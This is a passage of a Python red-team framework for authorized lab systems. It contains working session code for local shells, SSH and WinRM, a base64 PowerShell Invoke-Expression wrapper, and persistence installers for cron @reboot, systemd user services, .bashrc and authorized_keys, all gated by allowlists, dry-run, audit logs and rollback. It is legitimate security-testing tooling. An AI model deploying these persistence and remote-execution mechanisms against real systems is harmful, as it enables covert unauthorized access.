"""Live-execution red-team core for operator-owned / lab / authorized systems.

This is the live counterpart to :mod:`app.universal` (simulation + audit
over provided data).  Everything here can change real state, so every
action is fenced in code -- not by convention:

* an explicit target allowlist is required (host, wildcard domain, IP,
  CIDR, or filesystem root); no allowlist, no live action;
* ``--redteam`` + ``--authorized`` + the state-changing approval gate;
* dry-run is the default: actions are planned and audited, nothing runs
  until the operator explicitly executes;
* every action is written to the audit log, including denials;
* the kill switch is checked before every step;
* every state change registers its inverse in a cleanup registry
  *before* it happens, so ``--cleanup`` can roll the engagement back.

Live vs simulated, plainly: shell sessions, persistence install/remove,
privilege-escalation checks, credential-access audit, SSH lateral
movement, the lab C2 listener/agent and evasion delivery in this module
execute for real against allowlisted targets.  WinRM is an interface
stub (transport injectable, no bundled protocol implementation).
"""

from __future__ import annotations

import base64
import hashlib
import ipaddress
import json
import os
import queue
import random
import re
import secrets
import shlex
import shutil
import socket
import stat
import subprocess
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
import uuid
from dataclasses import dataclass, field
from datetime import datetime, timezone
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from typing import Any, Callable, Dict, Iterable, List, Optional, Sequence, Tuple

from .models import Finding, ScanResult, Severity
from .universal import AuditLog, KillSwitch, KillSwitchEngaged, evasion_variants

LIVE_ACTIONS = ("session", "privesc", "credentials", "persistence",
                "lateral", "c2", "evasion")
PERSISTENCE_TYPES = ("cron", "systemd-user", "shell-rc", "authorized-keys")
_MARKER = "webripper-live"
_MAX_OUTPUT = 65536
_SECRET_RE = re.compile(
    r"(?i)\b(password|passwd|pwd|secret|token|api[_-]?key|authorization)"
    r"\b(\s*[:=]\s*)(\S+)")


def _now() -> str:
    return datetime.now(timezone.utc).isoformat()


def _redact_text(text: str, limit: int = 2000) -> str:
    text = _SECRET_RE.sub(lambda m: f"{m.group(1)}{m.group(2)}[redacted]",
                          str(text or ""))
    text = re.sub(r"-----BEGIN [A-Z ]*PRIVATE KEY-----.*?-----END [A-Z ]*PRIVATE KEY-----",
                  "[private key redacted]", text, flags=re.S)
    return text[:limit]


def _direct_open(req: Any, timeout: float = 5.0) -> Any:
    from .http_budget import acquire_budget
    acquire_budget("live_redteam")
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    return opener.open(req, timeout=timeout)


def _finding(sev: Severity, title: str, description: str, *,
             confidence: str = "LIKELY", evidence: str = "",
             url: str = "", file_path: str = "", **meta: Any) -> Finding:
    metadata = {"tier": "operator-confirmed", "mode_lane": "live_redteam",
                "live": True}
    metadata.update(meta)
    return Finding(severity=sev, category="live_redteam", title=title,
                   description=description, evidence=_redact_text(evidence),
                   url=url, file_path=file_path, confidence=confidence,
                   metadata=metadata, tier="operator-confirmed")


# ---------------------------------------------------------------------------
# Target allowlist
# ---------------------------------------------------------------------------

def _host_of(target: str) -> str:
    text = str(target or "").strip()
    if "://" in text:
        return (urllib.parse.urlparse(text).hostname or "").lower()
    text = text.split("/")[0].split("@")[-1]
    if text.startswith("[") and "]" in text:
        return text[1:text.index("]")].lower()
    if text.count(":") == 1:
        text = text.split(":")[0]
    return text.lower()


@dataclass
class TargetAllowlist:
    """Explicit operator allowlist.  Empty means nothing is allowed."""

    entries: Tuple[str, ...] = ()

    @classmethod
    def parse(cls, spec: Any) -> "TargetAllowlist":
        if isinstance(spec, TargetAllowlist):
            return spec
        if isinstance(spec, (list, tuple, set)):
            items = [str(s) for s in spec]
        else:
            items = re.split(r"[,\n;]+", str(spec or ""))
        return cls(tuple(i.strip() for i in items if i and i.strip()))

    def __bool__(self) -> bool:
        return bool(self.entries)

    def matches_host(self, target: str) -> bool:
        host = _host_of(target)
        if not host:
            return False
        for entry in self.entries:
            e = entry.strip().lower()
            if e in ("localhost", "loopback", "127.0.0.1", "::1") and host in (
                    "localhost", "127.0.0.1", "::1"):
                return True
            if e.startswith("*."):
                if host == e[2:] or host.endswith(e[1:]):
                    return True
                continue
            try:
                net = ipaddress.ip_network(e, strict=False)
                if ipaddress.ip_address(host) in net:
                    return True
                continue
            except ValueError:
                pass
            if host == _host_of(e):
                return True
        return False

    def matches_path(self, path: Any) -> bool:
        try:
            resolved = Path(path).expanduser().resolve()
        except (OSError, RuntimeError):
            return False
        for entry in self.entries:
            e = entry.strip()
            if e.lower() in ("local", "localhost", "loopback"):
                # Local execution still needs a filesystem root entry;
                # a host token alone never authorizes arbitrary paths.
                continue
            if "/" not in e and "\\" not in e and not e.startswith("~"):
                continue
            try:
                root = Path(e).expanduser().resolve()
            except (OSError, RuntimeError):
                continue
            if resolved == root or root in resolved.parents:
                return True
        return False

    def to_dict(self) -> Dict[str, Any]:
        return {"entries": list(self.entries)}


# ---------------------------------------------------------------------------
# Cleanup / rollback registry
# ---------------------------------------------------------------------------

@dataclass
class CleanupRegistry:
    """Inverse operations for every state change, persisted as JSON.

    Inverses are registered *before* the change executes.  Rollback
    itself goes through the live rails (allowlist + approval + audit).
    """

    path: str = ""
    entries: List[Dict[str, Any]] = field(default_factory=list)

    def __post_init__(self) -> None:
        if self.path and os.path.exists(self.path):
            try:
                data = json.loads(Path(self.path).read_text(encoding="utf-8"))
                if isinstance(data, dict):
                    self.entries = list(data.get("entries") or [])
                elif isinstance(data, list):
                    self.entries = list(data)
            except (OSError, ValueError):
                self.entries = []

    def register(self, action: str, target: str,
                 inverse: Dict[str, Any]) -> str:
        entry = {"id": uuid.uuid4().hex[:12], "at": _now(),
                 "action": action, "target": target,
                 "inverse": inverse, "status": "pending"}
        self.entries.append(entry)
        self.save()
        return entry["id"]

    def save(self) -> None:
        if not self.path:
            return
        parent = os.path.dirname(os.path.abspath(self.path))
        os.makedirs(parent, exist_ok=True)
        tmp = self.path + ".tmp"
        Path(tmp).write_text(json.dumps({"entries": self.entries}, indent=2),
                             encoding="utf-8")
        os.replace(tmp, self.path)
        try:
            os.chmod(self.path, 0o600)
        except OSError:
            pass

    def pending(self) -> List[Dict[str, Any]]:
        return [e for e in self.entries if e.get("status") == "pending"]

    def to_dict(self) -> Dict[str, Any]:
        counts: Dict[str, int] = {}
        for e in self.entries:
            counts[str(e.get("status"))] = counts.get(str(e.get("status")), 0) + 1
        return {"path": self.path, "counts": counts,
                "entries": [{k: v for k, v in e.items() if k != "inverse"}
                            | {"inverse_type": (e.get("inverse") or {}).get("type", "")}
                            for e in self.entries]}


def _apply_inverse(inverse: Dict[str, Any]) -> str:
    kind = str(inverse.get("type") or "")
    path = Path(str(inverse.get("path") or ""))
    if kind == "remove_file":
        if path.exists():
            path.unlink()
            return f"removed {path}"
        return f"already absent {path}"
    if kind == "restore_backup":
        backup = Path(str(inverse.get("backup") or ""))
        if backup.exists():
            path.parent.mkdir(parents=True, exist_ok=True)
            shutil.copyfile(backup, path)
            backup.unlink()
            return f"restored {path} from backup"
        return f"backup missing for {path}"
    if kind == "remove_block":
        marker = str(inverse.get("marker") or _MARKER)
        if not path.exists():
            return f"already absent {path}"
        text = path.read_text(encoding="utf-8", errors="ignore")
        pattern = re.compile(
            r"\n?# >>> " + re.escape(marker) + r" >>>.*?# <<< "
            + re.escape(marker) + r" <<<\n?", re.S)
        new = pattern.sub("\n", text)
        if inverse.get("delete_if_empty") and not new.strip():
            path.unlink()
            return f"removed block and empty file {path}"
        path.write_text(new, encoding="utf-8")
        return f"removed block from {path}"
    if kind == "remove_line":
        line = str(inverse.get("line") or "")
        if not path.exists():
            return f"already absent {path}"
        lines = path.read_text(encoding="utf-8", errors="ignore").splitlines()
        kept = [ln for ln in lines if ln.strip() != line.strip()]
        path.write_text("\n".join(kept) + ("\n" if kept else ""),
                        encoding="utf-8")
        return f"removed line from {path}"
    raise ValueError(f"unknown inverse type {kind!r}")


# ---------------------------------------------------------------------------
# Live context: the rails every action passes through
# ---------------------------------------------------------------------------

@dataclass
class ActionRecord:
    action: str
    target: str
    status: str            # planned | executed | denied | failed | cleaned
    detail: str = ""
    cleanup_id: str = ""
    at: str = field(default_factory=_now)

    def to_dict(self) -> Dict[str, Any]:
        return {"action": self.action, "target": self.target,
                "status": self.status, "detail": _redact_text(self.detail, 500),
                "cleanup_id": self.cleanup_id, "at": self.at}


@dataclass
class LiveContext:
    redteam: bool = False
    authorized: bool = False
    allowlist: TargetAllowlist = field(default_factory=TargetAllowlist)
    dry_run: bool = True
    approval_gate: Any = None
    audit: AuditLog = field(default_factory=AuditLog)
    kill_switch: KillSwitch = field(default_factory=KillSwitch)
    cleanup: CleanupRegistry = field(default_factory=CleanupRegistry)
    decider: str = "operator"
    actions: List[ActionRecord] = field(default_factory=list)

    @property
    def execute(self) -> bool:
        return not self.dry_run

    def _deny(self, action: str, target: str, reason: str) -> PermissionError:
        self.audit.record(action, mode="redteam", target=target,
                          decision="denied", detail=reason,
                          decider=self.decider)
        self.actions.append(ActionRecord(action, target, "denied", reason))
        return PermissionError(f"{action}: {reason}")

    def require(self, action: str, target: str, *,
                kind: str = "host") -> None:
        """All rails, in order.  Raises PermissionError / KillSwitchEngaged."""
        try:
            self.kill_switch.check(action)
        except KillSwitchEngaged:
            self.audit.record(action, mode="redteam", target=target,
                              decision="denied", detail="kill switch engaged",
                              decider=self.decider)
            self.actions.append(ActionRecord(action, target, "denied",
                                             "kill switch engaged"))
            raise
        if not self.redteam:
            raise self._deny(action, target, "live lane requires --redteam")
        if not self.authorized:
            raise self._deny(action, target, "live lane requires --authorized")
        if not self.allowlist:
            raise self._deny(action, target,
                             "explicit target allowlist required "
                             "(--live-allowlist)")
        allowed = (self.allowlist.matches_path(target) if kind == "path"
                   else self.allowlist.matches_host(target))
        if not allowed:
            raise self._deny(action, target,
                             f"target not in allowlist: {target}")
        if self.approval_gate is not None and not self.approval_gate.check(
                action, "state-changing"):
            raise self._deny(action, target,
                             "state-changing approval gate denied")
        self.audit.record(
            action, mode="redteam", target=target,
            decision="approved" if self.execute else "approved-dry-run",
            detail="execute" if self.execute else "dry-run plan only",
            decider=self.decider)

    def record(self, action: str, target: str, status: str,
               detail: str = "", cleanup_id: str = "") -> ActionRecord:
        rec = ActionRecord(action, target, status, detail, cleanup_id)
        self.actions.append(rec)
        self.audit.record(action, mode="redteam", target=target,
                          decision=status, detail=_redact_text(detail, 300),
                          decider=self.decider)
        return rec

    def rollback(self) -> List[Dict[str, Any]]:
        """Run pending inverses newest-first.  Dry-run lists them only."""
        results: List[Dict[str, Any]] = []
        for entry in reversed(self.cleanup.pending()):
            inverse = entry.get("inverse") or {}
            target = str(inverse.get("path") or entry.get("target") or "")
            action = f"cleanup:{entry.get('action')}"
            if self.dry_run:
                # Still enforce rails for the plan.
                self.require(action, target, kind="path")
                self.record(action, target, "planned",
                            f"would apply {inverse.get('type')}",
                            entry["id"])
                results.append({"id": entry["id"], "status": "planned",
                                "detail": str(inverse.get("type"))})
                continue
            self.require(action, target, kind="path")
            try:
                detail = _apply_inverse(inverse)
                entry["status"] = "done"
                entry["cleaned_at"] = _now()
                self.record(action, target, "cleaned", detail, entry["id"])
                results.append({"id": entry["id"], "status": "done",
                                "detail": detail})
            except Exception as exc:  # keep rolling back the rest
                entry["status"] = "failed"
                entry["error"] = str(exc)
                self.record(action, target, "failed", str(exc), entry["id"])
                results.append({"id": entry["id"], "status": "failed",
                                "detail": str(exc)})
            self.cleanup.save()
        return results

    def to_dict(self) -> Dict[str, Any]:
        return {"dry_run": self.dry_run, "execute": self.execute,
                "allowlist": self.allowlist.to_dict(),
                "actions": [a.to_dict() for a in self.actions],
                "cleanup": self.cleanup.to_dict(),
                "kill_switch_engaged": self.kill_switch.engaged}


# ---------------------------------------------------------------------------
# Session core
# ---------------------------------------------------------------------------

@dataclass
class CommandResult:
    command: str
    stdout: str = ""
    stderr: str = ""
    exit_code: Optional[int] = None
    duration: float = 0.0
    timed_out: bool = False
    session_id: str = ""
    dry_run: bool = False

    def to_dict(self) -> Dict[str, Any]:
        return {"command": _redact_text(self.command, 500),
                "stdout": _redact_text(self.stdout),
                "stderr": _redact_text(self.stderr),
                "exit_code": self.exit_code,
                "duration": round(self.duration, 3),
                "timed_out": self.timed_out,
                "session_id": self.session_id, "dry_run": self.dry_run}


class BaseSession:
    """Managed session: queue, timeouts, recording, ledger capture."""

    transport = "base"
    # Shell dialect of the far end; drives marker protocol + privesc set.
    shell_kind = "posix"  # posix | powershell | cmd
    platform = "posix"    # posix | windows

    def __init__(self, ctx: LiveContext, target: str, *,
                 name: str = "", ledger: Any = None,
                 recording_path: str = "") -> None:
        self.ctx = ctx
        self.target = target
        self.target_kind = "host"
        self.id = uuid.uuid4().hex[:10]
        self.name = name or f"{self.transport}-{self.id}"
        self.ledger = ledger
        self.recording_path = recording_path
        self.recording: List[Dict[str, Any]] = []
        self._queue: "queue.Queue[Tuple[str, float, queue.Queue]]" = queue.Queue()
        self._worker: Optional[threading.Thread] = None
        self._closed = False

    # -- transport hook -------------------------------------------------
    def _run(self, command: str, timeout: float) -> CommandResult:
        raise NotImplementedError

    def close(self) -> None:
        self._closed = True

    # -- public API -----------------------------------------------------
    def execute(self, command: str, timeout: float = 30.0) -> CommandResult:
        self.ctx.require(f"live_session_{self.transport}", self.target,
                         kind=self.target_kind)
        if self.ctx.dry_run:
            result = CommandResult(command=command, session_id=self.id,
                                   dry_run=True)
            self._record(result)
            self.ctx.record(f"live_session_{self.transport}", self.target,
                            "planned", command)
            return result
        self.ctx.kill_switch.check("live_session")
        started = time.time()
        result = self._run(command, timeout)
        result.duration = time.time() - started
        result.session_id = self.id
        self._record(result)
        self.ctx.record(f"live_session_{self.transport}", self.target,
                        "executed" if not result.timed_out else "failed",
                        f"{command} -> exit {result.exit_code}")
        return result

    def _record(self, result: CommandResult) -> None:
        entry = {"at": _now(), "session": self.name,
                 "transport": self.transport, "target": self.target,
                 **result.to_dict()}
        self.recording.append(entry)
        if self.recording_path:
            try:
                parent = os.path.dirname(os.path.abspath(self.recording_path))
                os.makedirs(parent, exist_ok=True)
                with open(self.recording_path, "a", encoding="utf-8") as fh:
                    fh.write(json.dumps(entry) + "\n")
            except OSError:
                pass
        if self.ledger is not None:
            try:
                self.ledger.record(
                    method="EXEC", url=f"session://{self.target}",
                    status=result.exit_code or 0,
                    source=f"live_session_{self.transport}",
                    request_body=result.command,
                    response_body=result.stdout,
                    elapsed_ms=result.duration * 1000,
                    error=result.stderr[:256] if result.timed_out else "")
            except Exception:
                pass

    def submit(self, command: str, timeout: float = 30.0) -> "queue.Queue":
        """Queue a command on the session worker; returns a result queue."""
        out: "queue.Queue" = queue.Queue()
        self._queue.put((command, timeout, out))
        if self._worker is None or not self._worker.is_alive():
            self._worker = threading.Thread(target=self._drain, daemon=True)
            self._worker.start()
        return out

    def _drain(self) -> None:
        while not self._closed:
            try:
                command, timeout, out = self._queue.get(timeout=0.2)
            except queue.Empty:
                return
            try:
                out.put(self.execute(command, timeout=timeout))
            except Exception as exc:
                out.put(exc)

    def replay(self, recording: Sequence[Dict[str, Any]],
               timeout: float = 30.0) -> List[CommandResult]:
        """Re-execute recorded commands (rails re-checked per command)."""
        return [self.execute(str(e.get("command") or ""), timeout=timeout)
                for e in recording if e.get("command")]


def _shell_kind(shell: str) -> str:
    """Dialect of a shell executable path: posix | powershell | cmd."""
    name = re.split(r"[\\/]", str(shell or ""))[-1].lower()
    if name.endswith(".exe"):
        name = name[:-4]
    if name in ("powershell", "pwsh"):
        return "powershell"
    if name == "cmd":
        return "cmd"
    return "posix"


def _default_shell(platform_name: Optional[str] = None,
                   which: Optional[Callable[[str], Optional[str]]] = None,
                   environ: Optional[Dict[str, str]] = None
                   ) -> Tuple[str, str]:
    """Default local shell for this OS.

    Windows: PowerShell (pwsh, then Windows PowerShell), else cmd.exe
    via COMSPEC.  Never ``bash``: on Windows that resolves to the WSL
    launcher (System32\\bash.exe), which fails outright when no distro
    is installed.  POSIX: bash, else sh.
    """
    platform_name = os.name if platform_name is None else platform_name
    which = shutil.which if which is None else which
    environ = dict(os.environ) if environ is None else environ
    if platform_name == "nt":
        for candidate in ("pwsh", "powershell"):
            found = which(candidate)
            if found:
                return found, "powershell"
        return environ.get("COMSPEC") or which("cmd") or "cmd.exe", "cmd"
    for candidate in ("bash", "sh"):
        found = which(candidate)
        if found:
            return found, "posix"
    return "sh", "posix"


# PowerShell reading commands from a redirected stdin consumes the whole
# stream as one script (no line-by-line execution), so a persistent
# session needs an explicit REPL loop.  Protocol: one ASCII line per
# command, ``__WR_EXEC__:<marker>:<base64-utf8 command>``; the wrapper
# Invoke-Expressions it in its own top-level scope (variables and
# location persist across commands) and prints ``<marker>:<exit code>``.
_PS_WRAPPER = r"""
$ErrorActionPreference = 'Continue'
$ProgressPreference = 'SilentlyContinue'
try { [Console]::OutputEncoding = [Text.Encoding]::UTF8 } catch {}
try { $OutputEncoding = [Text.Encoding]::UTF8 } catch {}
while ($true) {
    $line = [Console]::In.ReadLine()
    if ($null -eq $line) { break }
    if ($line -eq '__WR_EXIT__') { break }
    if (-not $line.StartsWith('__WR_EXEC__:')) { continue }
    $rest = $line.Substring(12)
    $sep = $rest.IndexOf(':')
    if ($sep -lt 0) { continue }
    $marker = $rest.Substring(0, $sep)
    $payload = $rest.Substring($sep + 1)
    $command = [Text.Encoding]::UTF8.GetString(
        [Convert]::FromBase64String($payload))
    $global:LASTEXITCODE = $null
    $code = 0
    try {
        Invoke-Expression $command
        $ok = $?
        if ($null -ne $global:LASTEXITCODE) {
            $code = [int]$global:LASTEXITCODE
        } elseif (-not $ok) {
            $code = 1
        }
    } catch {
        Write-Output $_.Exception.Message
        $code = 1
    }
    Write-Output ($marker + ':' + $code)
    [Console]::Out.Flush()
}
"""

# cmd.exe prompt sentinel: set as PROMPT so any prompt the shell prints
# to a redirected stdout can be stripped from captured output.
_CMD_PROMPT = "__WRP__"


def _shell_argv(shell: str, kind: str) -> List[str]:
    if kind == "powershell":
        encoded = base64.b64encode(
            _PS_WRAPPER.encode("utf-16le")).decode("ascii")
        return [shell, "-NoLogo", "-NoProfile", "-NonInteractive",
                "-EncodedCommand", encoded]
    if kind == "cmd":
        return [shell, "/Q"]
    return [shell]


def _default_live_command(session_type: str = "local") -> str:
    """Platform-appropriate identity command for a fresh session."""
    if session_type == "winrm":
        return "whoami; hostname"
    if session_type == "local" and os.name == "nt":
        _, kind = _default_shell()
        return "whoami & hostname" if kind == "cmd" else "whoami; hostname"
    return "id; hostname"


class LocalSession(BaseSession):
    """Persistent local shell (tmux-like): state survives across commands.

    Cross-platform: bash/sh on POSIX; PowerShell (REPL wrapper) or
    cmd.exe on Windows.  An explicit ``shell=`` is honoured and its
    dialect inferred from the executable name.
    """

    transport = "local"

    def __init__(self, ctx: LiveContext, *, cwd: str = "",
                 shell: str = "", sandbox: Any = None,
                 **kw: Any) -> None:
        super().__init__(ctx, cwd or "localhost", **kw)
        self.target_kind = "path" if cwd else "host"
        self.cwd = cwd
        # Opt-in execution sandbox (app.sandbox.Sandbox).  When set:
        # every command's programs must be allowlisted (redirection /
        # substitution denied), the shell spawns with a scrubbed env,
        # a jailed cwd, and POSIX rlimits.  Default None = legacy path,
        # byte-for-byte unchanged.
        self.sandbox = sandbox
        if sandbox is not None:
            # Fail fast if the session cwd escapes the sandbox jail.
            sandbox.popen_kwargs(cwd or "")
        if shell:
            self.shell, self.shell_kind = shell, _shell_kind(shell)
        else:
            self.shell, self.shell_kind = _default_shell()
        self.platform = ("windows" if self.shell_kind in
                         ("powershell", "cmd") else "posix")
        self._proc: Optional[subprocess.Popen] = None
        self._lock = threading.Lock()

    # -- process lifecycle ----------------------------------------------
    @staticmethod
    def _close_streams(proc: Optional[subprocess.Popen]) -> None:
        if proc is None:
            return
        for stream in (proc.stdin, proc.stdout):
            if stream is not None:
                try:
                    stream.close()
                except Exception:
                    pass

    def _terminate(self, proc: Optional[subprocess.Popen]) -> None:
        if proc is None:
            return
        try:
            if proc.poll() is None:
                proc.kill()
        except Exception:
            pass
        try:
            proc.wait(timeout=3)
        except Exception:
            pass
        self._close_streams(proc)
        if self._proc is proc:
            self._proc = None

    def _ensure(self) -> subprocess.Popen:
        if self._proc is not None and self._proc.poll() is not None:
            self._close_streams(self._proc)
            self._proc = None
        if self._proc is None:
            env = None
            kwargs: Dict[str, Any] = {}
            if self.sandbox is not None:
                extra = ({"PROMPT": _CMD_PROMPT}
                         if self.shell_kind == "cmd" else None)
                # PROMPT is not in the default env allowlist; declare it
                # via extra_env only for this spawn by merging after.
                kwargs = self.sandbox.popen_kwargs(self.cwd or "")
                env = kwargs.pop("env", None)
                if extra and env is not None:
                    env = {**env, **extra}
                kwargs["cwd"] = kwargs.get("cwd") or (self.cwd or None)
            elif self.shell_kind == "cmd":
                env = {**os.environ, "PROMPT": _CMD_PROMPT}
            if os.name == "nt":
                kwargs["creationflags"] = getattr(
                    subprocess, "CREATE_NO_WINDOW", 0)
            cwd = kwargs.pop("cwd", self.cwd or None)
            self._proc = subprocess.Popen(
                _shell_argv(self.shell, self.shell_kind),
                stdin=subprocess.PIPE, stdout=subprocess.PIPE,
                stderr=subprocess.STDOUT, text=True, encoding="utf-8",
                errors="replace", bufsize=1, cwd=cwd,
                env=env, **kwargs)
        return self._proc

    def _payload(self, command: str, marker: str) -> str:
        if self.shell_kind == "powershell":
            encoded = base64.b64encode(command.encode("utf-8")).decode()
            return f"__WR_EXEC__:{marker}:{encoded}\n"
        if self.shell_kind == "cmd":
            return f"{command}\r\necho {marker}:%ERRORLEVEL%\r\n"
        return f"{command}\n echo {marker}:$?\n"

    def _run(self, command: str, timeout: float) -> CommandResult:
        if self.sandbox is not None:
            ok, reason = self.sandbox.check_shell_command(command)
            if not ok:
                self.ctx.audit.record(
                    "live_session_local", mode="redteam", target=self.target,
                    decision="denied", detail=f"sandbox: {reason}",
                    decider=self.ctx.decider)
                return CommandResult(
                    command=command, exit_code=None,
                    stderr=f"sandbox denied: {reason}")
        with self._lock:
            marker = f"__WR_DONE_{uuid.uuid4().hex}__"
            proc: Optional[subprocess.Popen] = None
            last_error: Optional[BaseException] = None
            # A shell can die between poll() and write(); retry once on
            # a fresh process instead of surfacing a raw OSError.
            for _attempt in range(2):
                proc = self._ensure()
                try:
                    assert proc.stdin is not None
                    proc.stdin.write(self._payload(command, marker))
                    proc.stdin.flush()
                    last_error = None
                    break
                except (OSError, ValueError) as exc:
                    last_error = exc
                    self._terminate(proc)
                    proc = None
            if proc is None or last_error is not None:
                return CommandResult(
                    command=command, exit_code=None,
                    stderr=f"local shell write failed: {last_error}")
            assert proc.stdout is not None
            lines: List[str] = []
            exit_code: Optional[int] = None
            deadline = time.time() + timeout
            timed_out = False
            # Read with a deadline via a helper thread (portable select
            # on pipes is not available everywhere).
            got: "queue.Queue[Optional[str]]" = queue.Queue()

            def reader() -> None:
                try:
                    for line in proc.stdout:  # type: ignore[union-attr]
                        got.put(line)
                        if marker in line:
                            return
                except Exception:
                    pass
                got.put(None)

            thread = threading.Thread(target=reader, daemon=True)
            thread.start()
            while True:
                remaining = deadline - time.time()
                if remaining <= 0:
                    timed_out = True
                    self._terminate(proc)
                    break
                try:
                    line = got.get(timeout=min(remaining, 0.5))
                except queue.Empty:
                    continue
                if line is None:  # shell exited / EOF
                    self._terminate(proc)
                    break
                if self.shell_kind == "cmd" and \
                        line.startswith(_CMD_PROMPT):
                    line = line[len(_CMD_PROMPT):]
                    if not line.strip():
                        continue
                if marker in line:
                    m = re.search(re.escape(marker) + r":(-?\d+)", line)
                    exit_code = int(m.group(1)) if m else None
                    # Keep any real output sharing the marker line.
                    prefix = line.split(marker)[0].strip()
                    if prefix:
                        lines.append(prefix + "\n")
                    break
                lines.append(line)
                if sum(len(x) for x in lines) > _MAX_OUTPUT:
                    # Shell is still producing; kill it so a stale
                    # marker cannot pollute the next command.
                    self._terminate(proc)
                    break
            return CommandResult(command=command,
                                 stdout="".join(lines)[:_MAX_OUTPUT],
                                 exit_code=exit_code, timed_out=timed_out)

    def close(self) -> None:
        super().close()
        with self._lock:
            proc, self._proc = self._proc, None
            if proc is None:
                return
            try:
                if proc.poll() is None:
                    exit_line = ("__WR_EXIT__\n"
                                 if self.shell_kind == "powershell"
                                 else "exit\n")
                    try:
                        if proc.stdin is not None:
                            proc.stdin.write(exit_line)
                            proc.stdin.flush()
                    except (OSError, ValueError):
                        pass
                    try:
                        proc.wait(timeout=3)
                    except Exception:
                        try:
                            proc.kill()
                        except Exception:
                            pass
                        try:
                            proc.wait(timeout=3)
                        except Exception:
                            pass
            finally:
                # Closing streams explicitly (suppressing the Windows
                # Errno 22 on flush-of-dead-pipe) avoids unraisable
                # exceptions when the Popen object is collected.
                self._close_streams(proc)


# Transport callable: (argv, timeout) -> (exit_code, stdout, stderr)
TransportFn = Callable[[List[str], float], Tuple[Optional[int], str, str]]


def _subprocess_transport(argv: List[str],
                          timeout: float) -> Tuple[Optional[int], str, str]:
    try:
        done = subprocess.run(argv, capture_output=True, text=True,
                              encoding="utf-8", errors="replace",
                              timeout=timeout)
        return done.returncode, done.stdout[:_MAX_OUTPUT], done.stderr[:_MAX_OUTPUT]
    except subprocess.TimeoutExpired as exc:
        return None, (exc.stdout or b"").decode(errors="ignore") \
            if isinstance(exc.stdout, bytes) else (exc.stdout or ""), "timeout"


class SSHSession(BaseSession):
    """SSH to an allowlisted host.  Key auth only; no password prompts."""

    transport = "ssh"

    def __init__(self, ctx: LiveContext, host: str, *, user: str = "",
                 port: int = 22, key_path: str = "",
                 transport_fn: Optional[TransportFn] = None, **kw: Any) -> None:
        super().__init__(ctx, host, **kw)
        self.host = host
        self.user = user
        self.port = int(port or 22)
        self.key_path = key_path
        self._transport = transport_fn or _subprocess_transport

    def argv(self, command: str) -> List[str]:
        dest = f"{self.user}@{self.host}" if self.user else self.host
        argv = ["ssh", "-p", str(self.port), "-o", "BatchMode=yes",
                "-o", "StrictHostKeyChecking=accept-new",
                "-o", "ConnectTimeout=10"]
        if self.key_path:
            argv += ["-i", self.key_path, "-o", "IdentitiesOnly=yes"]
        argv += [dest, command]
        return argv

    def _run(self, command: str, timeout: float) -> CommandResult:
        code, out, err = self._transport(self.argv(command), timeout)
        return CommandResult(command=command, stdout=out, stderr=err,
                             exit_code=code, timed_out=code is None)


class WinRMSession(BaseSession):
    """WinRM interface stub: inject a transport to make it live.

    No WinRM protocol implementation is bundled; with no transport the
    session refuses to run rather than pretending.  A transport callable
    with the same signature as SSH's makes it fully functional.
    """

    transport = "winrm"
    shell_kind = "powershell"
    platform = "windows"

    def __init__(self, ctx: LiveContext, host: str, *, user: str = "",
                 port: int = 5985, use_tls: bool = False,
                 transport_fn: Optional[TransportFn] = None, **kw: Any) -> None:
        super().__init__(ctx, host, **kw)
        self.host, self.user = host, user
        self.port, self.use_tls = int(port or 5985), use_tls
        self._transport = transport_fn

    def _run(self, command: str, timeout: float) -> CommandResult:
        if self._transport is None:
            raise NotImplementedError(
                "WinRM transport not bundled; inject transport_fn")
        scheme = "https" if self.use_tls else "http"
        argv = ["winrm", f"{scheme}://{self.host}:{self.port}/wsman",
                self.user, command]
        code, out, err = self._transport(argv, timeout)
        return CommandResult(command=command, stdout=out, stderr=err,
                             exit_code=code, timed_out=code is None)


class SessionManager:
    def __init__(self, ctx: LiveContext) -> None:
        self.ctx = ctx
        self.sessions: Dict[str, BaseSession] = {}

    def add(self, session: BaseSession) -> BaseSession:
        self.sessions[session.name] = session
        return session

    def get(self, name: str) -> BaseSession:
        return self.sessions[name]

    def close_all(self) -> None:
        for session in self.sessions.values():
            try:
                session.close()
            except Exception:
                pass

    def to_dict(self) -> Dict[str, Any]:
        return {"sessions": [
            {"name": s.name, "id": s.id, "transport": s.transport,
             "target": s.target, "commands": len(s.recording)}
            for s in self.sessions.values()]}


# ---------------------------------------------------------------------------
# Live post-exploitation actions (allowlisted root / session)
# ---------------------------------------------------------------------------

def _persistence_path(root: Path, kind: str) -> Path:
    return {
        "cron": root / "var" / "spool" / "cron" / "crontabs" / "webripper-live",
        "systemd-user": root / ".config" / "systemd" / "user" / "webripper-live.service",
        "shell-rc": root / ".bashrc",
        "authorized-keys": root / ".ssh" / "authorized_keys",
    }[kind]


def _persistence_content(kind: str, command: str, public_key: str) -> str:
    if kind == "cron":
        return (f"# >>> {_MARKER} >>>\n"
                f"@reboot {command}\n"
                f"# <<< {_MARKER} <<<\n")
    if kind == "systemd-user":
        return (f"# >>> {_MARKER} >>>\n[Unit]\n"
                "Description=WebRipper live lab service\n[Service]\n"
                f"ExecStart=/bin/sh -c {shlex.quote(command)}\n"
                "[Install]\nWantedBy=default.target\n"
                f"# <<< {_MARKER} <<<\n")
    if kind == "shell-rc":
        return (f"# >>> {_MARKER} >>>\n{command}\n# <<< {_MARKER} <<<\n")
    if kind == "authorized-keys":
        if not public_key.strip():
            raise ValueError("authorized-keys persistence needs a public key")
        return (f"# >>> {_MARKER} >>>\n{public_key.strip()} "
                f"{_MARKER}\n# <<< {_MARKER} <<<\n")
    raise ValueError(f"unknown persistence type {kind!r}")


def install_persistence(ctx: LiveContext, root: str, kind: str, *,
                        command: str = "echo webripper-live",
                        public_key: str = "") -> Dict[str, Any]:
    """Install one persistence mechanism under an allowlisted root.

    The inverse is registered before any write.  Dry-run plans only.
    """
    if kind not in PERSISTENCE_TYPES:
        raise ValueError(f"unknown persistence type {kind!r}; "
                         f"expected {PERSISTENCE_TYPES}")
    root_path = Path(root).expanduser()
    target = _persistence_path(root_path, kind)
    action = f"live_persistence_{kind}"
    ctx.require(action, str(root_path), kind="path")
    content = _persistence_content(kind, command, public_key)
    existed = target.exists()
    already = existed and _MARKER in target.read_text(
        encoding="utf-8", errors="ignore")
    if ctx.dry_run:
        ctx.record(action, str(target), "planned",
                   f"would {'update' if already else 'install'} {kind} "
                   f"at {target}")
